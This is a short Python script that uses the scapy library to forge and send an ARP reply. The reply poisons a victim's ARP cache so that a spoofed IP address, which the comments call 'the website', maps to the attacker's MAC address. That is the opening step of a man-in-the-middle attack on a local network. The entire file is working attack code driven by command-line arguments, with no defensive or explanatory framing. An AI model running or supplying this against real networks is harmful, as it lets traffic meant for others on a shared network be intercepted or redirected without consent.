import scapy.all as scapy
from scapy.all import ARP
import sys

victimIP = sys.argv[1]
victimMAC = sys.argv[2]
localMAC = sys.argv[3]
pretendIP = sys.argv[4]

arpPoisonPacket = scapy.Ether(dst=victimMAC)/ARP(
    op=2,                  # ARP reply ("is-at")
    psrc=pretendIP,     # pretend to be the website
    hwsrc=localMAC,          # ...at MY mac
    pdst=victimIP,     # tell the victim
    hwdst=victimMAC)

scapy.sendp(arpPoisonPacket)